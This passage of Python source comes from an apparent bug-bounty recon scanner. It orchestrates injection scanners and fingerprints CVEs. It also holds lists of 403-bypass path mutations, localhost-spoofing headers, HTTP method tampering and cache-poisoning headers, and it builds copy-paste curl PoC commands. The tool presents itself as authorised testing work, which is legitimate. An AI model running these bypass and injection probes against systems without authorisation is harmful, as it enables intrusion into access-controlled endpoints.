            "command": f"echo '{u}' | kxss   # then dalfox url '{u}' to confirm",
            "remediation": "Context-aware output encoding; confirm exploitability with dalfox."})
    return findings


def run_external_injection(urls: list, oob: str = "", active: bool = False,
                           min_conf: float = 0.8, base_url: str = "",
                           out_dir: Path = None) -> tuple:
    """Drive EVERY installed external scanner at full capability. Returns
    (findings, ran) where `ran` is the list of tools that actually executed."""
    findings, ran = [], []
    if shutil.which("dalfox"):
        ran.append("dalfox")
        findings += run_dalfox(urls, oob=oob, active=active, min_conf=min_conf)
    if shutil.which("kxss"):
        ran.append("kxss")
        findings += run_kxss(urls)
    # nuclei's DAST fuzzing engine — SQLi/XSS/SSTI/cmdi/SSRF/CRLF/LFI on params.
    if active and shutil.which("nuclei"):
        ran.append("nuclei-dast")
        findings += run_nuclei_dast(urls, base_url=base_url, oob=oob, out_dir=out_dir)
    if active and shutil.which("sqlmap"):
        ran.append("sqlmap")
        findings += run_sqlmap(urls, active=active, base_url=base_url)
    if active and shutil.which("ghauri"):
        ran.append("ghauri")
        findings += run_ghauri(urls, active=active)
    if active and shutil.which("commix"):
        ran.append("commix")
        findings += run_commix(urls, active=active)
    if shutil.which("crlfuzz"):
        ran.append("crlfuzz")
        findings += run_crlfuzz(urls, active=active)
    return findings, ran


def parse_nuclei_jsonl(text: str) -> list:
    findings, seen = [], set()
    for line in text.splitlines():
        line = line.strip()
        if not line: continue
        try: n = json.loads(line)
        except json.JSONDecodeError: continue
        tid = n.get("template-id",""); murl = n.get("matched-at","")
        key = f"{tid}:{murl}"
        if key in seen: continue
        seen.add(key)
        info = n.get("info",{}); sev = info.get("severity","info").capitalize()
        findings.append({"severity":sev,"category":"nuclei","title":info.get("name",tid),"url":murl,
            "evidence":info.get("description","")[:200],"command":f"nuclei -u {murl.split('?')[0]} -id {tid}",
            "remediation":info.get("remediation","")})
    return findings

def _norm_body(raw: bytes) -> str:
    """Letters-only, lowercased, length-capped signature of a body.
    Two responses with the same signature are the 'same page' regardless of the
    path echoed into them — this is how we detect SPA / catch-all responses."""
    txt = raw[:8000].decode("utf-8", errors="replace").lower()
    return re.sub(r"[^a-z]", "", txt)[:2000]

_ERROR_BODY_RE = re.compile(
    r'("status(code)?"\s*:\s*[45]\d\d|'          # {"statuscode":404 ...}
    r'"error"\s*:\s*(true|"not\s*found")|'        # {"error":"not found"}
    r'\b404\b.{0,15}not\s*found|'                 # 404 Not Found
    r'page\s+not\s+found|'
    r'\bnginx\b.{0,40}(not\s*found|bad\s*gateway|forbidden))', re.I)

def check_cve_fingerprints(base_url: str) -> list:
    """Fingerprint known-vulnerable products — with aggressive FP suppression.

    Kills the three classic false positives: (1) catch-all 404 JSON/HTML that
    echoes the requested path (so '/moveit/' 'matches' 'MOVEit'); (2) SPA index
    served for every path; (3) weak keywords matching as substrings ('nable' in
    'enable'). We only flag when a REAL product page answers — not an error page."""
    findings = []
    base = base_url.rstrip("/")

    # ── per-host baseline: hit a random path to learn the catch-all response ──
    rnd = "/zz" + "".join(random.choices(string.ascii_lowercase, k=14)) + "zz"
    base_status, base_sig = None, None
    try:
        bs, _bh, bb = http_get(base + rnd, follow=False, timeout=8)
        base_status, base_sig = bs, _norm_body(bb)
    except Exception:
        pass

    for check in CVE_CHECKS:
        hit = None
        for path in check["paths"]:
            url = base + path
            try:
                status, hdrs, body = http_get(url, follow=False, timeout=8)
            except Exception:
                continue

            # 1) reject hard error / not-found statuses outright
            if status in (404, 410) or status >= 500:
                continue
            # 1b) reject 3xx redirects: a product page is a 200 (or a 401/403
            #     login), never a redirect. A 308/301 to add a trailing slash puts
            #     the requested path in the Location header, which otherwise makes
            #     '/moveit/' 'match' MOVEit. (Fixed the v4.8 cody.fluttercee FP.)
            if 300 <= status < 400:
                continue

            decoded = body[:8000].decode("utf-8", errors="replace").lower()
            sig = _norm_body(body)

            # 2) reject catch-all: same body signature as the random baseline
            if base_sig and sig == base_sig and (base_status is None or status == base_status):
                continue
            # 3) reject bodies that announce themselves as errors / not-found
            if _ERROR_BODY_RE.search(decoded):
                continue

            # 4) strip the echoed request path so path-echo can't match keywords —
            #    from BODY *and* headers (e.g. a reflected Location: /moveit/).
            variants = {path.lower(), unquote(path).lower()}
            variants |= {seg for p in list(variants) for seg in re.split(r"[/_.\-]", p) if len(seg) > 3}
            h = norm_headers(hdrs)
            header_str = " ".join(f"{k}: {v}" for k, v in h.items()).lower()
            text = decoded + " " + header_str
            for v in sorted(variants, key=len, reverse=True):
                if v:
                    text = text.replace(v, " ")

            # 5) match keywords with word boundaries (no substring bleed)
            for keyword in check["match"]:
                k = keyword.lower()
                if re.search(r"(?<![a-z0-9])" + re.escape(k) + r"(?![a-z0-9])", text):
                    snippet = decoded[:200].replace("\n", " ").strip()
                    hit = (url, keyword, snippet, status)
                    break
            if hit:
                break

        if hit:
            url, matched_on, matched_body, status = hit
            findings.append({"severity": check["severity"], "category": "cve-fingerprint",
                "title": f"{check['cve']} — {check['product']}", "url": url,
                "evidence": (f"Fingerprint '{matched_on}' in a live {status} response "
                             f"(not a 404/catch-all). Body: {matched_body[:150]}"),
                "command": f'curl -si "{url}"', "remediation": check["remediation"]})
    return findings

# ══════════════════════════════════════════════════════════════════════════════
# v5.1 — LIVE CVE FEED (fresh CVEs from NVD, keyed to detected technology)
# Queries the public NVD API 2.0 by product keyword. Only generic product names
# leave the host (e.g. "nginx") — never the target identity. Graceful on failure.
# ══════════════════════════════════════════════════════════════════════════════
NVD_API = "https://services.nvd.nist.gov/rest/json/cves/2.0"
# tech tokens we will NOT send to NVD (too generic → noise)
_CVE_FEED_STOPWORDS = {"html", "http", "https", "json", "api", "web", "server",
                       "javascript", "css", "cdn", "cache", "unknown", "static"}


def _cvss_severity(metrics: dict) -> tuple:
    """Extract (score, label) from an NVD metrics object, preferring CVSS v3.1."""
    for key in ("cvssMetricV31", "cvssMetricV30", "cvssMetricV2"):
        arr = metrics.get(key) or []
        if arr:
            data = arr[0].get("cvssData", {})
            score = data.get("baseScore", 0.0)
            sev = (arr[0].get("baseSeverity") or data.get("baseSeverity") or "").capitalize()
            if not sev:
                sev = ("Critical" if score >= 9 else "High" if score >= 7
                       else "Medium" if score >= 4 else "Low")
            return float(score or 0), sev
    return 0.0, "Info"


def fetch_cves_for_tech(keyword: str, since_year: int = 2023, limit: int = 8) -> list:
    """Return recent CVE leads for a product keyword from the live NVD feed."""
    out = []
    kw = keyword.strip()
    if not kw or kw.lower() in _CVE_FEED_STOPWORDS or len(kw) < 3:
        return out
    try:
        url = f"{NVD_API}?keywordSearch={quote(kw)}&resultsPerPage=20"
        st, _, body = http_get(url, timeout=15)
        if st != 200:
            return out
        data = json.loads(body.decode("utf-8", "replace"))
    except Exception:
        return out
    vulns = data.get("vulnerabilities", []) or []
    rows = []
    for v in vulns:
        cve = v.get("cve", {})
        cid = cve.get("id", "")
        published = cve.get("published", "") or ""
        try:
            year = int(published[:4])
        except Exception:
            year = 0
        if year < since_year:
            continue
        desc = ""
        for d in cve.get("descriptions", []):
            if d.get("lang") == "en":
                desc = d.get("value", ""); break
        score, sev = _cvss_severity(cve.get("metrics", {}) or {})
        rows.append((year, score, cid, sev, desc))
    rows.sort(key=lambda r: (r[0], r[1]), reverse=True)
    for year, score, cid, sev, desc in rows[:limit]:
        if sev in ("Info", "Low"):
            continue
        out.append({"severity": sev, "category": "cve-feed",
            "title": f"{cid} — possible match for detected tech '{kw}' (CVSS {score})",
            "url": f"https://nvd.nist.gov/vuln/detail/{cid}",
            "detail": f"NVD {year}: {desc[:240]}",
            "evidence": f"Fetched live from NVD for keyword '{kw}'. LEAD ONLY — confirm the exact "
                        "product+version is in use and the endpoint is actually vulnerable.",
            "command": f"nuclei -u <TARGET> -id {cid}   # or search nuclei-templates/ for {cid}",
            "remediation": f"Verify the running version; patch per the {cid} advisory."})
    return out


def run_cve_feed(result: "ScanResult", max_keywords: int = 10) -> list:
    """Pull fresh CVE leads for every unique detected technology token."""
    keywords = set()
    for techs in (result.technologies or {}).values():
        for t in techs:
            # split "nginx 1.18" → "nginx"; keep product words only
            tok = re.split(r"[\s/]+", str(t))[0].strip().lower()
            if tok and tok not in _CVE_FEED_STOPWORDS and len(tok) >= 3:
                keywords.add(tok)
    findings, seen = [], set()
    for kw in list(keywords)[:max_keywords]:
        for f in fetch_cves_for_tech(kw):
            if f["title"].split(" ")[0] not in seen:
                seen.add(f["title"].split(" ")[0])
                findings.append(f)
    return findings


# ── NEW (v4.0): Cache-poisoning / Host-override reflection ────────────────────
CACHE_POISON_HEADERS = [
    ("X-Forwarded-Host",   "cachepoison.example.com"),
    ("X-Host",             "cachepoison.example.com"),
    ("X-Forwarded-Server", "cachepoison.example.com"),
    ("X-Forwarded-Scheme", "nothttps"),
]

# ══════════════════════════════════════════════════════════════════════════════
# v4.6: unauthenticated access-control-bypass + TLS downgrade
# (generalised from an authorised engagement — dot-encoding/..; path-normalisation
#  WAF bypass, X-Forwarded-* spoofing, 307→http. NO login / cookies / session.)
# ══════════════════════════════════════════════════════════════════════════════

def path_bypass_variants(path: str) -> list:
    """Path-normalisation mutations used to bypass edge/WAF path ACLs.

    Deduplicated, order-preserving. Based on the %2e / ..; / //-style tricks
    (Kettle path-normalisation, nginx/CF edge-vs-origin parsing differentials).
    """
    p = path if path.startswith("/") else "/" + path
    seg = p.lstrip("/")
    variants = [
        # ── original v4.x set (kept first; pinned by tests) ──────────────────
        "/%2e/" + seg,
        "/" + seg + "/..;/",
        "/" + seg + "%2f",
        "/." + seg,
        "//" + seg,
        "/%2e" + seg,
        "/" + seg + "/.",
        "/" + seg + "..;/",
        "/;/" + seg,
        "/" + seg + "%00",
        # ── v5.0: expanded 403-bypass path matrix ────────────────────────────
        # trailing-char / normalisation tricks the edge ACL splits on
        "/" + seg + "/",
        "/" + seg + "//",
        "/" + seg + "/.",
        "/" + seg + "/./",
        "/" + seg + "?",
        "/" + seg + "??",
        "/" + seg + "#",
        "/" + seg + ".json",
        "/" + seg + ".html",
        "/" + seg + "~",
        "/" + seg + "%20",
        "/" + seg + "%09",
        "/" + seg + "%2e",
        "/" + seg + "%23",
        # leading / embedded separators + path-param (;) tricks
        "/./" + seg,
        "/%2e/%2e/" + seg,
        "/;" + seg,
        "/" + seg + ";/",
        "/" + seg + ";foo=bar",
        "/.;/" + seg,
        "/..;/" + seg,
        # dot-segment / double-encoding (edge-vs-origin parser differential)
        "/%252e/" + seg,
        "/%c0%ae%c0%ae/" + seg,          # overlong UTF-8 ../
        "/..%2f" + seg,
        "/%2e%2e%2f" + seg,
        # case + tab/CR injection into the first segment
        "/" + seg.upper() if seg else "/",
        "/\t" + seg,
        "/" + seg + "\t",
    ]
    seen, out = set(), []
    for v in variants:
        if v not in seen:
            seen.add(v); out.append(v)
    return out


# Header sets that frequently bypass IP/host-based access control on an origin
# that trusts a fronting proxy. Each is tried against a 401/403 endpoint.
HEADER_BYPASS_SETS = [
    {"X-Forwarded-For": "127.0.0.1"},
    {"X-Forwarded-For": "localhost"},
    {"X-Real-IP": "127.0.0.1"},
    {"X-Originating-IP": "127.0.0.1"},
    {"X-Forwarded-Host": "localhost"},
    {"X-Custom-IP-Authorization": "127.0.0.1"},
    {"X-Original-URL": "/"},
    {"X-Rewrite-URL": "/"},
    {"X-Forwarded-Proto": "http"},
]

# v5.0: extra single-header spoofs (kept out of HEADER_BYPASS_SETS so that list
# stays single-header-dicts for the pinned test; these are merged in at runtime).
HEADER_BYPASS_EXTRA = [
    {"X-Forwarded-For": "10.0.0.1"},
    {"X-Forwarded-For": "192.168.0.1"},
    {"X-Client-IP": "127.0.0.1"},
    {"X-Host": "localhost"},
    {"X-Forwarded-Server": "localhost"},
    {"Forwarded": "for=127.0.0.1;host=localhost;proto=http"},
    {"X-ProxyUser-Ip": "127.0.0.1"},
    {"True-Client-IP": "127.0.0.1"},          # Akamai/Cloudflare trusted header
    {"CF-Connecting-IP": "127.0.0.1"},
    {"X-Original-URL": "%2f"},
    {"Referer": "https://localhost/"},
    {"X-Forwarded-Host": "127.0.0.1"},
]

# Multi-header combos — the origin often trusts a *pair* (IP + proto, or an
# edge-rewrite header pointing the request back at the protected path).
HEADER_BYPASS_COMBOS = [
    {"X-Forwarded-For": "127.0.0.1", "X-Forwarded-Proto": "http"},
    {"X-Original-URL": "/", "X-Forwarded-For": "127.0.0.1"},
    {"X-Forwarded-For": "127.0.0.1", "X-Forwarded-Host": "localhost"},
    {"True-Client-IP": "127.0.0.1", "X-Forwarded-For": "127.0.0.1"},
]

# HTTP method tampering — an ACL that only guards GET often leaves POST/PUT/
# PATCH/TRACE/OPTIONS (or an unknown verb many frameworks route like GET) open.
METHOD_BYPASS = ["POST", "PUT", "PATCH", "DELETE", "OPTIONS", "HEAD", "TRACE", "CONNECT", "FOO",
                 # WebDAV verbs — frameworks often route these to GET logic while the
                 # ACL only guards GET/POST (per 2025 403-bypass write-ups + HackTricks).
                 "PROPFIND", "MOVE", "COPY", "MKCOL", "LOCK"]

# Status codes that, when they REPLACE a 401/403 baseline, mean a different
# (often less-protected) code path was reached: the classic "403 → 302" tell.
# 200/201 get the stronger content-based check; these are the status-change set.
BYPASS_STATUS_CHANGE = {200, 201, 204, 301, 302, 303, 307, 308, 405, 500, 501, 502}


def _status_change_bypass(base_status: int, variant_status: int) -> bool:
    """True if a 401/403 baseline turned into a materially different status.

    This is the manual-tester heuristic: with Burp you note that the blocked
    403 becomes a 302 (redirect into the app), a 405 (method reached the route
    but verb rejected → route exists behind the ACL), or a 500 (payload hit
    real server-side code). Each is worth a hand check — not proof on its own.
    """
    if base_status not in (401, 403):
        return False
    if variant_status == base_status:
        return False
    return variant_status in BYPASS_STATUS_CHANGE


def is_cleartext_downgrade(target_url: str, location: str) -> bool:
    """True if an https target redirects to a cleartext http:// Location."""
    if not target_url.lower().startswith("https://") or not location:
        return False
    loc = location.strip().lower()
    # Protocol-relative (//host) keeps the scheme → not a downgrade.
    return loc.startswith("http://")


# Body markers that mean the "200" is really still an access-denied/error page
# (CDNs and origins often serve a 200 "Forbidden"/challenge page).
ACCESS_DENIED_MARKERS = (
    "403 forbidden", "401 unauthorized", "access denied", "not authorized",
    "forbidden", "attention required", "you have been blocked", "request blocked",
    "error 403", "error 401", "permission denied", "sign in", "log in to continue",
    # WAF / block pages that return HTTP 200 with a rejection body
    "request rejected", "requested url was rejected", "consult with your administrator",
    "support id", "web application firewall", "incident id", "your request has been blocked",
    "blocked by", "unauthorized access", "not acceptable",
)


def looks_like_access_denied(body_text: str) -> bool:
    """True if a body (even a 200) is really a forbidden/login/challenge page."""
    t = (body_text or "")[:2000].lower()
    return any(m in t for m in ACCESS_DENIED_MARKERS)


def _candidate_bypass(status: int, body: bytes, base_body: bytes) -> bool:
    """A 200 only counts as a possible bypass if it is real, distinct content."""
    if status not in (200, 201):
        return False
    if not body or len(body) <= 150:          # tiny stub / empty = not real access
        return False
    if base_body is not None and body == base_body:  # identical to the denied page
        return False
    if looks_like_access_denied(body.decode("utf-8", "replace")):
        return False
    return True


def _hdr_curl(url: str, hdrs: dict = None, method: str = "GET") -> str:
    """Build a copy-paste curl one-liner for a bypass variant."""
    parts = []
    if method != "GET":
        parts.append(f"-X {method}")
    for k, v in (hdrs or {}).items():
        parts.append(f'-H "{k}: {v}"')
    extra = (" " + " ".join(parts)) if parts else ""
    return f'curl -sk -o /dev/null -w "%{{http_code}} %{{size_download}}\\n"{extra} "{url}"'


def detect_access_control_bypass(url: str) -> list:
    """If `url` is 401/403, hunt for a bypass via path-norm, trusted-proxy
    header spoofs/combos, and HTTP method tampering.

    Two classes of signal, both re-confirmed on a second request so transient
    edge noise and unstable boundaries drop out:

      • STRONG  — a variant returns 200/201 with distinct, non-error content
                  (High: reportable access to protected content).
      • CHANGE  — a 403/401 that becomes 302/301/307/405/500/… (Medium: the
                  "403→302" tell that a different, often less-protected, code
                  path was reached — needs a manual Burp follow-up to prove).

    Emits copy-paste curl + ffuf one-liners for each candidate.
    """
    findings = []
    try:
        base_status, _, base_body = http_get(url, follow=False)
    except Exception:
        return findings
    if base_status not in (401, 403):
        return findings

    from urllib.parse import urlsplit
    parts = urlsplit(url)
    origin = f"{parts.scheme}://{parts.netloc}"
    path = parts.path or "/"

    def _confirmed(variant_url: str, headers=None, method: str = "GET") -> tuple:
        """200-content bypass: request once, re-confirm stable. Returns (ok, body)."""
        try:
            st, _, body = http_get(variant_url, headers=headers, method=method, follow=False)
        except Exception:
            return (False, b"")
        if not _candidate_bypass(st, body, base_body):
            return (False, b"")
        try:
            b2, _, _ = http_get(url, follow=False)
            v2s, _, v2b = http_get(variant_url, headers=headers, method=method, follow=False)
        except Exception:
            return (False, b"")
        if b2 not in (401, 403):
            return (False, b"")
        if not _candidate_bypass(v2s, v2b, base_body):
            return (False, b"")
        return (True, v2b)

    def _confirmed_change(variant_url: str, headers=None, method: str = "GET") -> tuple:
        """Status-change bypass (403→3xx/405/5xx). Re-confirms twice. Returns (ok, status)."""
        try:
            st, _, _ = http_get(variant_url, headers=headers, method=method, follow=False)
        except Exception:
            return (False, 0)
        if not _status_change_bypass(base_status, st):
            return (False, 0)
        try:
            b2, _, _ = http_get(url, follow=False)
            v2s, _, _ = http_get(variant_url, headers=headers, method=method, follow=False)
        except Exception:
            return (False, 0)
        if b2 not in (401, 403):
            return (False, 0)                         # boundary not stable
        if not _status_change_bypass(base_status, v2s):
            return (False, 0)                         # not reproducible
        return (True, v2s)

    strong_hit = False       # cap: one strong finding per URL keeps the report clean
    change_hit = False

    # 1) path-normalisation variants ─────────────────────────────────────────
    for vp in path_bypass_variants(path):
        vu = origin + vp
        if not strong_hit:
            ok, body = _confirmed(vu)
            if ok:
                strong_hit = True
                findings.append({"severity": "High", "category": "access-bypass",
                    "title": "Access-control bypass via path normalisation (200 content)",
                    "url": vu,
                    "detail": f"Baseline {url} = HTTP {base_status}; variant = HTTP 200 "
                              f"({len(body)} bytes of distinct content, confirmed twice). "
                              "Edge/WAF path ACL bypassed — protected content served.",
                    "command": _hdr_curl(vu),
                    "command2": f'ffuf -w /dev/null -u "{vu}" -mc all   # compare to baseline {base_status}',
                    "remediation": "Normalise the path BEFORE the ACL check; match edge and origin parsers."})
                continue
        if not change_hit:
            ok, st = _confirmed_change(vu)
            if ok:
                change_hit = True
                findings.append({"severity": "Medium", "category": "access-bypass",
                    "title": f"Possible ACL bypass via path normalisation ({base_status}→{st})",
                    "url": vu,
                    "detail": f"Baseline {url} = HTTP {base_status}; variant = HTTP {st} "
                              "(confirmed twice). A different code path was reached — the "
                              "classic 403→3xx/405 tell. Follow the redirect / inspect the "
                              "body in Burp to confirm real access. Needs manual proof.",
                    "command": _hdr_curl(vu),
                    "command2": f'curl -sik "{vu}"   # inspect Location / body after the status flip',
                    "remediation": "Normalise the path BEFORE the ACL check; match edge and origin parsers."})

    # 2) trusted-proxy header spoofs + combos ────────────────────────────────
    for hdrs in HEADER_BYPASS_SETS + HEADER_BYPASS_EXTRA + HEADER_BYPASS_COMBOS:
        label = ", ".join(f"{k}: {v}" for k, v in hdrs.items())
        if not strong_hit:
            ok, body = _confirmed(url, headers=hdrs)
            if ok:
                strong_hit = True
                findings.append({"severity": "High", "category": "access-bypass",
                    "title": "Access-control bypass via trusted-proxy header spoof (200 content)",
                    "url": url,
                    "detail": f"Baseline HTTP {base_status}; with [{label}] = HTTP 200 "
                              f"({len(body)} bytes of distinct content, confirmed twice). "
                              "Origin trusts a client-supplied proxy header.",
                    "command": _hdr_curl(url, hdrs),
                    "remediation": "Never trust X-Forwarded-*/X-Original-URL/Forwarded from clients; strip them at the edge."})
                continue
        if not change_hit:
            ok, st = _confirmed_change(url, headers=hdrs)
            if ok:
                change_hit = True
                findings.append({"severity": "Medium", "category": "access-bypass",
                    "title": f"Possible ACL bypass via header spoof ({base_status}→{st})",
                    "url": url,
                    "detail": f"Baseline HTTP {base_status}; with [{label}] = HTTP {st} "
                              "(confirmed twice). Origin reacts to a client-supplied proxy "
                              "header — reached a different code path. Needs manual proof.",
                    "command": _hdr_curl(url, hdrs),
                    "remediation": "Never trust X-Forwarded-*/X-Original-URL/Forwarded from clients; strip them at the edge."})

    # 3) HTTP method tampering ────────────────────────────────────────────────
    for m in METHOD_BYPASS:
        if not strong_hit:
            ok, body = _confirmed(url, method=m)
            if ok:
                strong_hit = True
                findings.append({"severity": "High", "category": "access-bypass",
                    "title": f"Access-control bypass via HTTP method tampering ({m})",
                    "url": url,
                    "detail": f"GET {url} = HTTP {base_status}; {m} = HTTP 200 "
                              f"({len(body)} bytes of distinct content, confirmed twice). "
                              "The ACL only guards GET.",
                    "command": _hdr_curl(url, method=m),
                    "remediation": "Apply the authorization check to ALL methods, not just GET; deny unknown verbs."})
                continue
        if not change_hit:
            ok, st = _confirmed_change(url, method=m)
            if ok:
                change_hit = True
                findings.append({"severity": "Medium", "category": "access-bypass",
                    "title": f"Possible ACL bypass via method tampering ({m}: {base_status}→{st})",
                    "url": url,
                    "detail": f"GET = HTTP {base_status}; {m} = HTTP {st} (confirmed twice). "
                              f"A 405 means the route exists behind the ACL but rejects {m}; "
                              "a 3xx/5xx means the verb reached different logic. Needs manual proof.",
                    "command": _hdr_curl(url, method=m),
                    "remediation": "Apply the authorization check to ALL methods, not just GET; deny unknown verbs."})
        if strong_hit and change_hit:
            break
    return findings


def detect_tls_downgrade(url: str) -> list:
    """Flag an https endpoint that 3xx-redirects to cleartext http://."""
    findings = []
    if not url.lower().startswith("https://"):
        return findings
    try:
        status, hdrs, _ = http_get(url, follow=False)
    except Exception:
        return findings
    location = hdrs.get("location") or hdrs.get("Location") or ""
    if 300 <= status < 400 and is_cleartext_downgrade(url, location):
        findings.append({"severity": "Medium", "category": "tls-downgrade",
            "title": "HTTPS endpoint redirects to cleartext HTTP",
            "url": url,
            "detail": f"HTTP {status} → Location: {location}. Traffic is downgraded to http:// "
                      "(MITM / cookie-leak exposure before HSTS can apply).",
            "command": f'curl -skI "{url}" | grep -i "^location"',
            "remediation": "Redirect only to https:// and send HSTS with includeSubDomains + preload."})
    return findings


def detect_cache_poisoning(base_url: str) -> list:
    """Probe for unkeyed-header reflection (classic web-cache-poisoning primitive).

    A random cache-buster query string is added so OUR probe keys to a unique
    URL and cannot poison the cache entry real users receive. We only report a
    High when the injected value reflects AND the response looks cacheable."""
    findings = []
    marker = "cachepoison.example.com"
    cb = "".join(random.choices(string.ascii_lowercase + string.digits, k=10))
    probe_url = base_url + ("&" if "?" in base_url else "?") + f"cb={cb}"
    try:
        for hdr, val in CACHE_POISON_HEADERS:
            try:
                st, h, b = http_get(probe_url, headers={hdr: val}, timeout=8)
            except Exception:
                continue
            h = norm_headers(h)
            body_head = b[:6000].decode("utf-8", "replace")
            mark = marker if hdr != "X-Forwarded-Scheme" else "nothttps"
            if mark in body_head or mark in h.get("location", ""):
                xcache = h.get("x-cache", "").lower()
                cacheable = bool(h.get("age") or "public" in h.get("cache-control", "").lower()
                                 or "hit" in xcache or "miss" in xcache)
                sev = "High" if cacheable else "Low"
                findings.append({
                    "severity": sev, "category": "cache-poison",
                    "title": f"Host/scheme override reflected via {hdr}"
                             + (" (response cacheable)" if cacheable else " (no cache signal)"),
                    "url": base_url,
                    "evidence": (f"Injected {hdr}: {val} → reflected in response. "
                                 f"Cache signals: X-Cache='{h.get('x-cache','')}' Age='{h.get('age','')}' "
                                 f"Cache-Control='{h.get('cache-control','')[:60]}'"),
                    "command": f'curl -si -H "{hdr}: {val}" "{base_url}"',
                    "remediation": ("Do not reflect Host / X-Forwarded-Host into HTML or absolute URLs; "
                                    "strip these headers at the edge or exclude them from the cache key."),
                })
    except Exception:
        pass
    return findings

# ── NEW (v4.0): retire.js-lite — outdated front-end library detection ─────────
JS_LIB_VERSION_PATTERNS = {
    "jQuery":    (r'jquery[.\-/]?v?(\d+\.\d+\.\d+)', "3.5.0",
                  "DOM XSS via htmlPrefilter (CVE-2020-11022/11023), fixed in 3.5.0"),
    "lodash":    (r'lodash[.\-/]?v?(\d+\.\d+\.\d+)', "4.17.21",
                  "Prototype pollution (CVE-2020-8203 / 2021-23337), fixed in 4.17.21"),
    "AngularJS": (r'angular[.\-/]?v?(1\.\d+\.\d+)', "1.8.3",
                  "Legacy AngularJS 1.x — repeated sandbox-escape XSS; migrate off 1.x"),
    "Bootstrap": (r'bootstrap[.\-/]?v?(\d+\.\d+\.\d+)', "4.3.1",
                  "XSS in data-target / tooltips (CVE-2019-8331), fixed in 4.3.1 / 3.4.1"),
    "Moment.js": (r'moment[.\-/]?v?(\d+\.\d+\.\d+)', "2.29.4",
                  "ReDoS / path traversal (CVE-2022-24785 / 2022-31129), fixed in 2.29.4"),
}

def _ver_tuple(v: str):
    return tuple(int(x) for x in v.split(".")[:3])

def detect_js_lib_versions(base_url: str, extra_text: str = "") -> list:
    findings, seen = [], set()
    text = extra_text
    try:
        _, _, body = http_get(base_url, timeout=8)
        text = body.decode("utf-8", "replace") + " " + extra_text
    except Exception:
        pass
    for lib, (pat, fixed, note) in JS_LIB_VERSION_PATTERNS.items():
        m = re.search(pat, text, re.I)
        if not m:
            continue
        ver = m.group(1)
        if lib in seen:
            continue
        try:
            outdated = _ver_tuple(ver) < _ver_tuple(fixed)
        except Exception:
            continue
        if outdated:
            seen.add(lib)
            findings.append({
                "severity": "Medium", "category": "outdated-lib",
                "title": f"Outdated {lib} {ver} (< {fixed})", "url": base_url,
                "evidence": f"{lib} {ver} detected — {note}",
                "command": f'curl -s "{base_url}" | grep -iEo "{lib.lower()}[.\\-/]?v?[0-9.]+"',
                "remediation": f"Upgrade {lib} to >= {fixed}.",
            })
    return findings

# ── NEW: ASCII severity bar chart ─────────────────────────────────────────────
_BANNER_ART = r"""    ____                  __        ____
   / __ )____  __  ______  / /___  __ / __ \___  _________  ____
  / __  / __ \/ / / / __ \/ __/ / / // /_/ / _ \/ ___/ __ \/ __ \
 / /_/ / /_/ / /_/ / / / / /_/ /_/ // _, _/  __/ /__/ /_/ / / / /
/_____/\____/\__,_/_/ /_/\__/\__, //_/ |_|\___/\___/\____/_/ /_/
                            /____/"""

def print_banner(domain, base_url, prof, mods_on, injection_on, active):
    """dalfox/xssrush-style splash — shown once, always (even in quiet mode)."""
    tag = "recon · scan · AI-triage — for authorised targets only"
    modline = ", ".join(mods_on) if mods_on else "core only"
    threads = HTTP_CFG.get("threads"); rate = HTTP_CFG.get("rate")
    if HAS_RICH:
        lines = [f"[bold cyan]{_BANNER_ART}[/bold cyan]"]
        meta = (f"[dim]v{VERSION}[/dim]   [bold]{tag}[/bold]\n"
                f"[cyan]Target [/cyan] [bold]{domain}[/bold]   "
                f"[cyan]URL[/cyan] {base_url}   [cyan]Profile[/cyan] {prof}\n"
                f"[cyan]Threads[/cyan] {threads}   [cyan]Rate[/cyan] {rate or 'unlimited'} r/s   "
                f"[cyan]Modules[/cyan] {modline}")
        if injection_on or active:
            extra = ", ".join(injection_on) or "active probes"
            meta += (f"\n[bold yellow]⚠ active/injection modules enabled:[/bold yellow] "
                     f"{extra} [dim]— only scan targets you are authorised to test[/dim]")
        ui.banner(lines)
        RAW.print(meta)
        RAW.print("")
    else:
        ui.banner([_BANNER_ART, f"v{VERSION}  {tag}",
                   f"Target {domain} | URL {base_url} | Profile {prof}",
                   f"Threads {threads} | Rate {rate or 'unlimited'} r/s | Modules {modline}"])
        if injection_on or active:
            ui.note(f"⚠ active/injection modules enabled — authorised targets only")
        RAW.print("")


def print_ascii_chart(findings: list):
    counts = {}
    for f in findings:
        s = f.get("severity","Info")
        counts[s] = counts.get(s,0) + 1
    total = max(len(findings), 1)
    bar_max = 30
    ui._clear_status()
    bar_col = {"Critical":"red","High":"yellow","Medium":"bright_yellow",
               "Low":"cyan","Info":"dim"}
    RAW.print("\n[bold]📊 Severity Distribution[/bold]" if HAS_RICH else "\n📊 Severity Distribution")
    RAW.print("─" * 50)
    for sev in ["Critical","High","Medium","Low","Info"]:
        c = counts.get(sev, 0)
        bar_len = int((c / total) * bar_max)
        bar = "█" * bar_len
        em = SEV_EMOJI.get(sev,"⚪")
        if HAS_RICH:
            col = bar_col.get(sev,"white")
            RAW.print(f"  {em} {sev:<10} [{col}]{bar:<30}[/{col}] {c}")
        else:
            RAW.print(f"  {em} {sev:<10} {bar:<30} {c}")
    RAW.print("─" * 50)

# ── Report generation ─────────────────────────────────────────────────────────
# ══════════════════════════════════════════════════════════════════════════════
#  EXPLOITATION LAYER — turn a raw finding into something reportable
#  For each finding: a report VERDICT + concrete exploitation/PoC steps + impact.
#  Verdicts:  yes    = exploitable, demonstrable impact (worth a report)
#             manual = real only if you prove concrete impact by hand first
#             no     = hardening/informational, NOT a standalone bounty report
# ══════════════════════════════════════════════════════════════════════════════
VERDICT_LABEL = {"yes":"✅ EXPLOITABLE", "manual":"🔶 NEEDS MANUAL PROOF",
                 "no":"⛔ NOT REPORTABLE ALONE"}

# ── Framework mapping (inspired by BitterSecurity/Decepticon's recon-methodology,
#    Apache-2.0; the referenced frameworks — MITRE ATT&CK, OWASP Top 10 / WSTG —
#    are public standards). Tagging findings to recognised frameworks is what makes
#    a report read as professional to a triager. ────────────────────────────────
FRAMEWORK_MAP = {
    "ssrf":                ("T1190 Exploit Public-Facing App", "A10:2021 SSRF",                    "WSTG-INPV-19"),
    "idor":                ("T1190 Exploit Public-Facing App", "A01:2021 Broken Access Control",   "WSTG-ATHZ-04"),
    "xss":                 ("T1059 Command & Scripting",        "A03:2021 Injection",               "WSTG-CLNT-01"),
    "xss-dalfox":          ("T1059 Command & Scripting",        "A03:2021 Injection",               "WSTG-CLNT-01"),
    "ssti":                ("T1190 Exploit Public-Facing App",  "A03:2021 Injection",               "WSTG-INPV-18"),
